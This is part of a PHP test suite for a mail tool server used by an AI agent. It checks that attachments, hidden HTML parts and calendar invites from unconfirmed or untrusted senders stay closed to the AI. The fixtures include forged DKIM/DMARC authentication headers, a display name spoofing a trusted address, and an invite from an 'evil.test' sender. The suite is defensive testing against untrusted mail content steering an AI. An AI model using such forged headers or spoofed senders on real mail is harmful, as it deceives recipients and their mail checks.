        $confirmed = "Authentication-Results: mx.example.test; dkim=pass header.d=corp.test; dmarc=pass header.from=corp.test\r\n";

        // A trusted sender, confirmed by the mail server: text, and the picture.
        $uid = $mail('Boss <boss@corp.test>', $confirmed, 'Confirmed');
        $r = $ai->call('read_message', ['account' => self::A, 'uid' => $uid, 'include_html' => true]);
        $this->assertStringContainsString('See the scan online [https://corp.test/scan?id=7]', $r['text'], 'where a link leads is part of the text');
        $this->assertArrayNotHasKey('html', $r);
        $this->assertStringContainsString('plain text only', $r['html_note']);
        $this->assertSame('image/png', $open($uid, 'scan.png')['image_mime']);
        $this->assertSame('image/png', $open($uid, 'scan.png', 'image')['image_mime']);
        $page = $open($uid, 'page.html')['text'];
        $this->assertStringContainsString('Page text more [https://corp.test/page]', $page);
        $this->assertStringNotContainsString('unseen', $page);
        $this->assertStringContainsString('Notes for you', $open($uid, 'notes.txt')['text']);
        foreach (['scan.png', 'page.html'] as $file) {
            try {
                $open($uid, $file, 'base64');
                $this->fail('no raw files');
            } catch (UserError $e) {
                $this->assertStringContainsString('text only', $e->getMessage());
            }
        }

        // The same address without the mail server's word for it, with someone else's word, or against it.
        $closed($mail('Boss <boss@corp.test>', '', 'Unconfirmed'), 'no sender check');
        $closed($mail('Boss <boss@corp.test>', str_replace('mx.example.test', 'mx.evil.test', $confirmed), 'Other name'), 'no sender check', 'image');
        $closed($mail('Boss <boss@corp.test>', "Authentication-Results: mx.example.test; dkim=pass header.d=evil.test; dmarc=fail header.from=corp.test\r\n" . $confirmed, 'Forged'),
            'does not come from corp.test');
        $r = $ai->call('read_message', ['account' => self::A, 'uid' => $uid]);
        $this->assertArrayNotHasKey('attachments_note', $r);
        // Only attached files: the HTML the e-mail is written in is not given as a file, nor can it be attached to another e-mail.
        $refused = function (string $tool, array $args, string $why): void {
            try {
                $this->ai()->call($tool, ['account' => self::A] + $args);
                $this->fail($why);
            } catch (UserError $e) {
                $this->assertStringContainsString($why, $e->getMessage());
            }
        };
        $refused('get_attachment', ['uid' => $uid, 'section' => '1', 'format' => 'text'], 'is no attached file');
        $refused('save_draft', ['subject' => 'Parts', 'body' => 'x', 'attachments' => [['uid' => $uid, 'section' => '1', 'filename' => 'a.txt']]], 'is no attached file');
        // A file keeps its ending when it is attached to another e-mail: as a .txt the page would be given with its hidden parts.
        $page = array_column($r['attachments'], 'section', 'name')['page.html'];
        $refused('save_draft', ['subject' => 'Renamed', 'body' => 'x', 'attachments' => [['uid' => $uid, 'section' => $page, 'filename' => 'a.txt']]], 'must keep the ending of page.html');
        // A stranger, however genuine, and a display name that looks like the trusted address.
        $genuine = "Authentication-Results: mx.example.test; dmarc=pass header.from=evil.test\r\n";
        $closed($mail('Mallory <mallory@evil.test>', $genuine, 'Stranger'), 'mallory@evil.test is not among the trusted');
        $closed($mail('"boss@corp.test" <mallory@evil.test>', $genuine, 'Looks alike'), 'mallory@evil.test is not among the trusted');

        // The e-mail says so, and an invitation in an attached file is not read either; one in the e-mail itself is.
        $ics = "BEGIN:VCALENDAR\r\nVERSION:2.0\r\nMETHOD:REQUEST\r\nBEGIN:VEVENT\r\nUID:e1@evil.test\r\nDTSTART:20270105T100000Z\r\nDTEND:20270105T110000Z\r\n"
            . "SUMMARY:Budget review\r\nORGANIZER:mailto:mallory@evil.test\r\nATTENDEE:mailto:" . self::A . "\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n";
        $invite = fn (string $how) => TestEnv::append('alice', 'INBOX', $genuine . "From: mallory@evil.test\r\nTo: " . self::A . "\r\nSubject: Invite $how\r\nMIME-Version: 1.0\r\n"
            . "Content-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Type: text/plain\r\n\r\nPlease come.\r\n--b\r\nContent-Type: text/calendar; method=REQUEST\r\n"
            . ($how === 'attached' ? "Content-Disposition: attachment; filename=invite.ics\r\n" : '') . "\r\n" . $ics . "--b--\r\n");
        $r = $ai->call('read_message', ['account' => self::A, 'uid' => $invite('attached')]);
        $this->assertStringContainsString('mallory@evil.test is not among the trusted', $r['attachments_note']);
        $this->assertArrayNotHasKey('invite', $r);
        $this->assertSame('Budget review', $ai->call('read_message', ['account' => self::A, 'uid' => $invite('inline')])['invite']['summary']);

        // "Find it" in the settings looks at the newest e-mails, not the oldest.
        // Some servers leave their name out of the note and write it in the sealed copy only.
        $mail('boss@corp.test', "Authentication-Results: spf=pass smtp.mailfrom=corp.test\r\n"
            . "ARC-Authentication-Results: i=1; mx.newest.test 1; dmarc=pass header.from=corp.test\r\n", 'Newest');
        $im = $ai->mail()->imap($ai->mail()->account(self::A));
        $this->assertSame(['server' => 'mx.newest.test', 'count' => 1, 'of' => 1], \AnyMailMcp\Mail\SenderCheck::detect($im, 1));

        // A file can be passed on unread, but it stays closed in the copy: in the draft of a forward ...
        $passedOn = function (string $account, string $folder, int $uid, string $what) use (&$ai): void {
            $r = $ai->call('read_message', ['account' => $account, 'folder' => $folder, 'uid' => $uid]);
            $this->assertStringContainsString('passed on unread', $r['attachments_note'], $what);
            try {
                $ai->call('get_attachment', ['account' => $account, 'folder' => $folder, 'uid' => $uid,
                    'section' => array_column($r['attachments'], 'section', 'name')['notes.txt']]);
                $this->fail($what . ' must stay closed');
            } catch (UserError $e) {
                $this->assertStringContainsString('passed on unread', $e->getMessage(), $what);
            }
        };
        $src = $mail('mallory@evil.test', $genuine, 'Pass on', ' (passed on)');
        $forward = $ai->call('forward_message', ['account' => self::A, 'uid' => $src, 'to' => 'x@y.test', 'body' => 'fyi']);
        $this->assertStringContainsString('stay closed in this e-mail too', $forward['content_note']);
        $passedOn(self::A, $forward['folder'], $forward['uid'], 'a forwarded file');
        // ... when the draft is forwarded again, and in a new e-mail of a mailbox that has no such rule.
        $again = $ai->call('forward_message', ['account' => self::A, 'folder' => $forward['folder'], 'uid' => $forward['uid'], 'to' => 'x@y.test', 'body' => 'fyi']);
        $passedOn(self::A, $again['folder'], $again['uid'], 'a file forwarded twice');
        $section = array_column($ai->call('read_message', ['account' => self::A, 'uid' => $src])['attachments'], 'section', 'name')['notes.txt'];
        $other = $ai->call('save_draft', ['account' => 'bob@example.test', 'to' => 'x@y.test', 'subject' => 'Files', 'body' => 'see',
            'attachments' => [['account' => self::A, 'uid' => $src, 'section' => $section]]]);
        $passedOn('bob@example.test', $other['folder'], $other['uid'], 'a file attached in another mailbox');
        // A mail program that saves or sends such a draft writes a new e-mail, without the header: the file is known all the same.
        $im = $ai->mail()->imap($ai->mail()->account(self::A));
        $raw = (string) $im->raw($forward['folder'], $forward['uid']);
        $this->assertStringContainsString("\r\nX-Unconfirmed-Attachments: yes\r\n", $raw);
        $resaved = TestEnv::append('alice', 'Drafts', str_replace("X-Unconfirmed-Attachments: yes\r\n", '', $raw), ['\\Draft']);
        $this->assertArrayNotHasKey('attachments_note', $ai->call('read_message', ['account' => self::A, 'folder' => 'Drafts', 'uid' => $resaved]));
        foreach (['notes.txt', 'scan.png', 'page.html'] as $file) {
            try {
                $open($resaved, $file, 'auto', 'Drafts');
                $this->fail($file . ' must stay closed in a copy without the header');
            } catch (UserError $e) {
                $this->assertStringContainsString('This file was passed on unread', $e->getMessage());
            }
        }
        $third = $ai->call('forward_message', ['account' => self::A, 'folder' => 'Drafts', 'uid' => $resaved, 'to' => 'x@y.test', 'body' => 'fyi']);
        $passedOn(self::A, $third['folder'], $third['uid'], 'a file passed on from such a copy');
        // The file stays closed wherever it turns up, also when a trusted sender sends the very same file later.
        try {
            $open($mail('Boss <boss@corp.test>', $confirmed, 'Same files', ' (passed on)'), 'notes.txt');
            $this->fail('a file that was passed on unread stays closed');
        } catch (UserError $e) {
            $this->assertStringContainsString('This file was passed on unread', $e->getMessage());
        }
        // Files from a confirmed, trusted sender are passed on open.
        $open1 = $ai->call('forward_message', ['account' => self::A, 'uid' => $uid, 'to' => 'x@y.test', 'body' => 'fyi']);
        $this->assertArrayNotHasKey('content_note', $open1);
        $this->assertStringContainsString('Notes for you', $open($open1['uid'], 'notes.txt', 'auto', $open1['folder'])['text']);

        // What the mailbox sent itself needs no check.
        $ai->call('send_message', ['account' => self::A, 'to' => 'bob@example.test', 'subject' => 'Own picture', 'body' => 'x',
            'attachments' => [['filename' => 'scan.png', 'content_base64' => base64_encode($png)]]]);
        $this->assertSame('image/png', $open(TestEnv::waitFor($im, 'Sent', 'Own picture')[0], 'scan.png', 'auto', 'Sent')['image_mime']);

        // Without the setting everything is as before.
        $settings(false);
        $ai = $this->ai();
        $stranger = $ai->call('list_messages', ['account' => self::A, 'subject' => 'Stranger'])['messages'][0]['uid'];
        $this->assertSame('image/png', $open($stranger, 'scan.png')['image_mime']);
        $this->assertStringContainsString('Notes for you', $open($stranger, 'notes.txt')['text']);
        $passedOn(self::A, $forward['folder'], $forward['uid'], 'a passed-on file, also without the setting');
        $this->assertSame(base64_encode($png), $open($stranger, 'scan.png', 'base64')['content_base64']);
        $r = $ai->call('read_message', ['account' => self::A, 'uid' => $stranger, 'include_html' => true]);
        $this->assertStringContainsString('<b>scan</b>', $r['html']);
        $this->assertStringContainsString('See the scan online', $r['text']);
        $this->assertStringNotContainsString('[https://', $r['text']);
    }
}
